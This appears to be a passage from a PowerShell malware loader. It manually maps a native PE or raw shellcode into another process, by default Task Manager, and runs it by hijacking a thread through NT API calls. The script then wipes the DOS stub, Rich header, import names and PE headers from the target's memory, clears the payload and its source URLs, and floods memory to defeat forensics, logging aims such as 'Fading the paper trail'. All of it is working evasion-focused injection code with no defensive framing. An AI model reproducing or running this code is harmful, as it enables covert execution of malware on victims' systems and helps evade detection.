            throw "$Label : NtGetContextThread failed 0x$(($sts -band 0xFFFFFFFF).ToString('X'))"
        }
        [Runtime.InteropServices.Marshal]::WriteInt64($ctx, 0xF8, $thunkAddr.ToInt64())
        $sts = $nt::NtSetContextThread($hThread, $ctx)
        if ($sts -ne 0) {
            $null = $nt::NtClose($hThread)
            throw "$Label : NtSetContextThread failed 0x$(($sts -band 0xFFFFFFFF).ToString('X'))"
        }
    } finally {
        [Runtime.InteropServices.Marshal]::FreeHGlobal($ctx)
    }

    $prev = [IntPtr]::Zero
    $sts = $nt::NtResumeThread($hThread, [ref]$prev)
    if ($sts -ne 0) {
        $null = $nt::NtClose($hThread)
        throw "$Label : NtResumeThread failed 0x$(($sts -band 0xFFFFFFFF).ToString('X'))"
    }
    $null = $nt::NtClose($hThread)
    return $thunkAddr
}

function Map {
    param($nt, [byte[]]$pe, [IntPtr]$procHandle)

    $lfanew = [BitConverter]::ToInt32($pe, 0x3C)
    if ((U32 $pe $lfanew) -ne 0x00004550) { throw "bad PE signature" }
    if ((U16 $pe ($lfanew + 4)) -ne 0x8664) { throw "payload is not x64" }

    $numSections   = U16 $pe ($lfanew + 6)
    $optSize       = U16 $pe ($lfanew + 20)
    $opt           = $lfanew + 24
    if ((U16 $pe $opt) -ne 0x20B) { throw "payload is not PE32+" }

    $entryRVA      = U32 $pe ($opt + 16)
    $imageBase     = [BitConverter]::ToInt64($pe, $opt + 24)
    $sizeOfImage   = U32 $pe ($opt + 56)
    $sizeOfHeaders = U32 $pe ($opt + 60)
    $sectOff       = $opt + $optSize
    $dataDir       = $opt + 112

    if ($entryRVA -eq 0) { throw "PE has no entry point" }
    if ((U32 $pe ($dataDir + 14*8)) -ne 0) { throw "payload is .NET - wrap it with donut.exe" }

    Log "x64 native PE, $numSections sections, SizeOfImage $sizeOfImage, entry RVA 0x$($entryRVA.ToString('X'))" "Info"

    $imgAddr = $null
    $allocSize = $sizeOfImage
    try {
        $r = Alloc $nt $procHandle $allocSize
        $imgAddr = $r[0]
    } catch {
        $allocSize = (($sizeOfImage + 0xFFFF) -band -0x10000)
        $r = Alloc $nt $procHandle $allocSize
        $imgAddr = $r[0]
    }

    $remoteBase = $imgAddr.ToInt64()
    Log "Image base allocated at 0x$($remoteBase.ToString('X'))" "Info"

    $img = New-Object byte[] $sizeOfImage
    [Array]::Copy($pe, 0, $img, 0, $sizeOfHeaders)
    for ($i = 0; $i -lt $numSections; $i++) {
        $sh    = $sectOff + ($i * 40)
        $vSize = U32 $pe ($sh + 8)
        $vAddr = U32 $pe ($sh + 12)
        $rSize = U32 $pe ($sh + 16)
        $rAddr = U32 $pe ($sh + 20)
        if ($rSize -gt 0 -and $rAddr -gt 0 -and $vAddr -gt 0) {
            $copyLen = [Math]::Min($rSize, $vSize)
            if ($copyLen -gt 0) { [Array]::Copy($pe, $rAddr, $img, $vAddr, $copyLen) }
        }
    }

    $delta = $remoteBase - $imageBase
    $relocRVA  = U32 $pe ($dataDir + 5*8)
    $relocSize = U32 $pe ($dataDir + 5*8 + 4)
    if ($delta -ne 0 -and $relocRVA -ne 0 -and $relocSize -ge 8) {
        $ro = [int]$relocRVA
        $endR = [int]($relocRVA + $relocSize)
        while ($ro -lt $endR) {
            $pageRVA = U32 $img $ro
            $blkSize = U32 $img ($ro + 4)
            if ($blkSize -lt 8) { break }
            $count = [int](($blkSize - 8) / 2)
            for ($e = 0; $e -lt $count; $e++) {
                $ent = [int](U16 $img ($ro + 8 + 2*$e))
                if (($ent -shr 12) -eq 10) {
                    $patchAddr = [int]($pageRVA + ($ent -band 0xFFF))
                    $old = [BitConverter]::ToInt64($img, $patchAddr)
                    [Array]::Copy([BitConverter]::GetBytes($old + $delta), 0, $img, $patchAddr, 8)
                }
            }
            $ro += [int]$blkSize
        }
    }

    $neededDlls = New-Object System.Collections.Generic.List[string]
    $scrubRanges = New-Object System.Collections.Generic.List[object]
    $scrubDelay = New-Object System.Collections.Generic.List[object]
    $impRVA = U32 $pe ($dataDir + 1*8)
    if ($impRVA -ne 0) {
        $descOff = [int]$impRVA
        while ($true) {
            $nameRVA = U32 $img ($descOff + 12)
            if ($nameRVA -eq 0) { break }

            $end = [int]$nameRVA
            while ($end -lt $img.Length -and $img[$end] -ne 0) { $end++ }
            $dllName = [System.Text.Encoding]::ASCII.GetString($img, [int]$nameRVA, ($end - [int]$nameRVA))
            $scrubRanges.Add(@([int]$nameRVA, ($end - [int]$nameRVA)))

            if (-not $neededDlls.Contains($dllName)) { $neededDlls.Add($dllName) }

            $localMod = $nt::LoadLibraryA($dllName)
            if ($localMod -eq [IntPtr]::Zero) {
                throw "cannot load $dllName locally - missing dependency in loader host"
            }

            $oft = U32 $img $descOff
            $ft  = U32 $img ($descOff + 16)
            $wOff = if ($oft -ne 0) { [int]$oft } else { [int]$ft }
            Thunks $nt $localMod $img $wOff ([int]$ft) $dllName $scrubDelay 'an import'
            $descOff += 20
        }
    }

    $delayRVA = U32 $pe ($dataDir + 13*8)
    if ($delayRVA -ne 0) {
        $dOff = [int]$delayRVA
        while ($true) {
            $attrs     = U32 $img $dOff
            $nameField = U32 $img ($dOff + 4)
            if ($nameField -eq 0) { break }
            $nameOff = if (($attrs -band 2) -ne 0) { [int]$nameField } else { [int]($nameField - $imageBase) }
            $iatField = U32 $img ($dOff + 12)
            $intField = U32 $img ($dOff + 16)
            $iatOff = if (($attrs -band 2) -ne 0) { [int]$iatField } else { [int]($iatField - $imageBase) }
            $intOff = if (($attrs -band 2) -ne 0) { [int]$intField } else { [int]($intField - $imageBase) }

            $end = $nameOff
            while ($end -lt $img.Length -and $img[$end] -ne 0) { $end++ }
            $dllName = [System.Text.Encoding]::ASCII.GetString($img, $nameOff, ($end - $nameOff))
            $scrubDelay.Add(@([int]$nameOff, ($end - [int]$nameOff)))

            if (-not $neededDlls.Contains($dllName)) { $neededDlls.Add($dllName) }

            $localMod = $nt::LoadLibraryA($dllName)
            if ($localMod -eq [IntPtr]::Zero) {
                throw "cannot load $dllName (delay-load) locally"
            }

            Thunks $nt $localMod $img $intOff $iatOff $dllName $scrubDelay 'delay import'
            $dOff += 32
        }
    }

    $stubText = [System.Text.Encoding]::ASCII.GetBytes('This program cannot be run in DOS mode')
    $stubLen  = $stubText.Length
    for ($p = 0; $p -lt (0x400 - $stubLen); $p++) {
        $hit = $true
        for ($j = 0; $j -lt $stubLen; $j++) { if ($img[$p + $j] -ne $stubText[$j]) { $hit = $false; break } }
        if ($hit) {
            for ($j = 0; $j -lt $stubLen; $j++) { $img[$p + $j] = 0 }
        }
    }
    $richPos = -1
    for ($p = 0x40; $p -lt ([int]$lfanew - 8); $p++) {
        if ($img[$p] -eq 0x52 -and $img[$p + 1] -eq 0x69 -and $img[$p + 2] -eq 0x63 -and $img[$p + 3] -eq 0x68) { $richPos = $p; break }
    }
    if ($richPos -gt 0x40) {
        $richKey = U32 $img ($richPos + 4)
        $dansPos = -1
        for ($p = $richPos - 4; $p -ge 0x40; $p -= 4) {
            if (((U32 $img $p) -bxor $richKey) -eq 0x536E6144) { $dansPos = $p; break }
        }
        if ($dansPos -ge 0x40) {
            for ($i = $dansPos; $i -lt ($richPos + 8); $i++) { $img[$i] = 0 }
        }
    }

    WMem $nt $procHandle $imgAddr $img
    if ($sizeOfHeaders -gt 0) { Prot $nt $procHandle $imgAddr $sizeOfHeaders 0x04 }
    $sectProt = New-Object System.Collections.Generic.List[object]
    for ($i = 0; $i -lt $numSections; $i++) {
        $sh2   = $sectOff + ($i * 40)
        $vSize = U32 $pe ($sh2 + 8)
        $vAddr = U32 $pe ($sh2 + 12)
        $chars = U32 $pe ($sh2 + 36)
        if ($vAddr -eq 0 -or $vSize -eq 0) { continue }
        $prot = 0x02
        if (($chars -band 0x20000000) -ne 0) { $prot = 0x20 }
        elseif (($chars -band 0x80000000) -ne 0) { $prot = 0x04 }
        $sectProt.Add(@([int]$vAddr, [int]$vSize, [int]$prot))
        Prot $nt $procHandle ([IntPtr]($remoteBase + $vAddr)) $vSize $prot
    }
    $null = $nt::FlushInstructionCache($procHandle, $imgAddr, [UIntPtr]::new($sizeOfImage))
    Log "Image written" "Step"
    if (-not (Alive $nt $procHandle)) { throw "target died after image write" }

    Preload $nt $procHandle $neededDlls.ToArray()

    $excRVA  = U32 $pe ($dataDir + 3*8)
    $excSize = U32 $pe ($dataDir + 3*8 + 4)
    if ($excRVA -ne 0 -and $excSize -ge 12) {
        $k32 = $nt::LoadLibraryA('kernel32.dll')
        $rtlAdd = Sym $nt $k32 'RtlAddFunctionTable'
        if ($rtlAdd -ne [IntPtr]::Zero) {
            Call $nt $procHandle $rtlAdd @(
                [IntPtr]($remoteBase + $excRVA),
                [IntPtr]([int]($excSize / 12)),
                [IntPtr]$remoteBase) -Label "RtlAddFunctionTable"
        }
    }

    $tlsIndex = -1
    $tlsBlock = [IntPtr]::Zero
    $tlsRVA = U32 $pe ($dataDir + 9*8)
    if ($tlsRVA -ne 0) {
        $cbVA  = [BitConverter]::ToInt64($img, $tlsRVA + 24)
        $cbOff = [int]($cbVA - $remoteBase)
        if ($cbOff -gt 0 -and ($cbOff + 8) -le $img.Length) {
            $i = 0
            while (($cbOff + 8*$i + 8) -le $img.Length) {
                $cb = [BitConverter]::ToInt64($img, $cbOff + 8*$i)
                if ($cb -eq 0) { break }
                Call $nt $procHandle ([IntPtr]$cb) @([IntPtr]$remoteBase, [IntPtr]1, [IntPtr]::Zero) -Label "TLS callback $i"
                $i++
            }
        }

        $tlsStartVA = [BitConverter]::ToInt64($img, $tlsRVA + 0)
        $tlsEndVA   = [BitConverter]::ToInt64($img, $tlsRVA + 8)
        $indexPtr   = [BitConverter]::ToInt64($img, $tlsRVA + 16)
        $zeroFill   = U32 $img ($tlsRVA + 32)
        $dataLen = [int]($tlsEndVA - $tlsStartVA)
        if ($dataLen -lt 0) { $dataLen = 0 }

        $k32b = $nt::LoadLibraryA('kernel32.dll')
        $tlsAllocAddr = Sym $nt $k32b 'TlsAlloc'
        if ($tlsAllocAddr -ne [IntPtr]::Zero -and ($dataLen + $zeroFill) -gt 0) {
            $tlsIndex = [int](CallRet $nt $procHandle $tlsAllocAddr -Label "TlsAlloc")
            if ($tlsIndex -ge 0 -and $tlsIndex -le 63) {
                $idxBytes = [BitConverter]::GetBytes([UInt32]$tlsIndex)
                $w5 = [UIntPtr]::Zero
                $null = $nt::NtWriteVirtualMemory($procHandle, [IntPtr]$indexPtr, $idxBytes, [UIntPtr]::new(4), [ref]$w5)

                $tlsBlock = [IntPtr]::Zero
                $blockSize = [IntPtr]($dataLen + $zeroFill)
                $sts = $nt::NtAllocateVirtualMemory($procHandle, [ref]$tlsBlock, [IntPtr]::Zero, [ref]$blockSize, 0x3000, 0x04)
                if ($sts -eq 0) {
                    if ($dataLen -gt 0) {
                        $tpl = New-Object byte[] $dataLen
                        [Array]::Copy($img, [int]($tlsStartVA - $remoteBase), $tpl, 0, $dataLen)
                        $w5 = [UIntPtr]::Zero
                        $null = $nt::NtWriteVirtualMemory($procHandle, $tlsBlock, $tpl, [UIntPtr]::new($dataLen), [ref]$w5)
                    }
                } else {
                    $tlsIndex = -1
                    $tlsBlock = [IntPtr]::Zero
                }
            } else {
                $tlsIndex = -1
            }
        }
    }

    if (-not (Alive $nt $procHandle)) { throw "target died before entry point" }

    if ($script:stubPage -ne $null -and $script:stubPage -ne [IntPtr]::Zero) {
        $a = $script:stubPage
        $s = [IntPtr]0
        $null = $nt::NtFreeVirtualMemory($procHandle, [ref]$a, [ref]$s, 0x8000)
        $script:stubPage = [IntPtr]::Zero
        $script:stubRx   = $false
    }

    if ($SeedNullGlobals -and $SeedGlobalRvas.Count -gt 0) {
        $scratch = [IntPtr]::Zero
        $scratchSize = [IntPtr]0x4000
        $st = $nt::NtAllocateVirtualMemory($procHandle, [ref]$scratch, [IntPtr]::Zero, [ref]$scratchSize, 0x3000, 0x04)
        if ($st -eq 0) {
            WMem $nt $procHandle $scratch (New-Object byte[] 0x4000)
            foreach ($rva in $SeedGlobalRvas) {
                $slot = [IntPtr]($remoteBase + [int64]$rva)
                WMem $nt $procHandle $slot ([BitConverter]::GetBytes($scratch.ToInt64()))
            }
        }
    }

    $entryAddr = [IntPtr]($remoteBase + $entryRVA)
    $thunkAddr = Run -nt $nt -procHandle $procHandle -entry $entryAddr -tlsIndex $tlsIndex -tlsBlock $tlsBlock -Label "entry"
    Log "Thread was hijacked" "Success"

    Start-Sleep -Seconds 8

    if (-not (Alive $nt $procHandle)) {
        Log "Target died after entry" "Error"
    }

    $allNames = New-Object System.Collections.Generic.List[object]
    $allNames.AddRange($scrubRanges)
    $allNames.AddRange($scrubDelay)
    if ($allNames.Count -gt 0 -and (Alive $nt $procHandle)) {
        $wr = Wipe $nt $procHandle $allNames $sectProt $remoteBase $img.Length
        $skipped = $wr[1]
        Log ("Scrubbed {0}/{1}{2}" -f ($wr[3] - $wr[2]), $wr[3],
            $(if ($skipped -gt 0) { " ($skipped skipped)" } else { '' })) "Step"
    }

    if (Alive $nt $procHandle) {
        $headerRanges = New-Object System.Collections.Generic.List[object]
        $headerRanges.Add(@(0, 2))
        $headerRanges.Add(@(0x3C, 4))
        $headerRanges.Add(@([int]$lfanew, 4))
        for ($i = 0; $i -lt $numSections; $i++) {
            $headerRanges.Add(@([int]($sectOff + ($i * 40)), 8))
        }
        $headerRanges.Add(@([int]($dataDir + 5 * 8), 8))
        if ($relocRVA -ne 0 -and $relocSize -ge 8 -and $relocSize -le 0x40000) {
            $headerRanges.Add(@([int]$relocRVA, [int]$relocSize))
        }
        $null = Wipe $nt $procHandle $headerRanges $sectProt $remoteBase $img.Length
        Log "Header blanked" "Step"
    }
}

function Nice {
    param([string]$name)
    switch ($name.ToLower()) {
        'taskmgr' { 'Task Manager' }
        default   { $name }
    }
}

function Open {
    param($nt, [string]$name)
    $proc = Get-Process $name -ErrorAction SilentlyContinue | Select-Object -First 1
    if (-not $proc) {
        try { Start-Process $name } catch { return $null }
        Log "$(Nice $name) opened" "Step"
        $t = 0
        while (-not ($proc = Get-Process $name -ErrorAction SilentlyContinue) -and $t -lt 40) {
            Start-Sleep -Milliseconds 250; $t++
        }
    }
    if (-not $proc) { Log "Failed to find $(Nice $name)" "Error"; return $null }

    $full = $nt::OpenProcess(0x1F0FFF, $false, $proc.Id)
    $err  = [Runtime.InteropServices.Marshal]::GetLastWin32Error()
    if ($full -eq [IntPtr]::Zero) {
        Log "Cannot open $(Nice $name): win32 error $err" "Error"
        return $null
    }
    return @{ proc = $proc; handle = $full }
}

$opened = Open -nt $nativeType -name $TargetProcess
if (-not $opened) { Log "No usable target process" "Error"; exit }
$p = $opened.proc
$h = $opened.handle
$targetName = Nice $TargetProcess
if (-not (Alive $nativeType $h)) {
    Log "$targetName is already terminating" "Error"
    exit
}
Log "$targetName found" "Success"

$thunkAddr = [IntPtr]::Zero

try {
    if ($payloadBytes[0] -eq 0x4D -and $payloadBytes[1] -eq 0x5A) {
        Log "Payload is a native PE - mapping manually..." "Info"
        Map -nt $nativeType -pe $payloadBytes -procHandle $h
    }
    else {
        Log "Payload is raw shellcode - injecting directly..." "Info"
        $addr = [IntPtr]::Zero
        $size = [IntPtr]($payloadBytes.Length + 0x200000)
        $sts = $nativeType::NtAllocateVirtualMemory($h, [ref]$addr, [IntPtr]::Zero, [ref]$size, 0x3000, 0x40)
        if ($sts -ne 0) { throw "allocation failed" }
        WMem $nativeType $h $addr $payloadBytes
        $null = $nativeType::FlushInstructionCache($h, $addr, [UIntPtr]::new($payloadBytes.Length))
        $thunkAddr = Run -nt $nativeType -procHandle $h -entry $addr -Label "shellcode"
        Log "Thread was hijacked" "Success"
    }
} catch {
    $null = $nativeType::NtClose($h)
    Log "Injection failed: $($_.Exception.Message)" "Error"
    exit
}

$null = $nativeType::NtClose($h)
Log "Injection complete" "Success"

Log "Fading the paper trail" "Step"

if ($null -ne $payloadBytes) { [Array]::Clear($payloadBytes, 0, $payloadBytes.Length) }
$PayloadUrls = $null

[GC]::Collect()
[GC]::WaitForPendingFinalizers()
[GC]::Collect()

$flood = New-Object System.Collections.Generic.List[object]
for ($i = 0; $i -lt 64; $i++) { $flood.Add((New-Object byte[] (1024 * 1024))) }
$flood.Clear()
$flood = $null

[GC]::Collect()
[GC]::WaitForPendingFinalizers()
[GC]::Collect()

Log "Nothing left worth reading" "Step"

$watchStart = Get-Date
for ($i = 0; $i -lt $ObserveSeconds; $i++) {
    Start-Sleep -Seconds 1
    $p.Refresh()
    if ($p.HasExited) {
        $elapsed = [int]((Get-Date) - $watchStart).TotalSeconds
        Log "$targetName died ${elapsed}s after injection" "Error"
        exit 1
    }
}
Write-Host ''
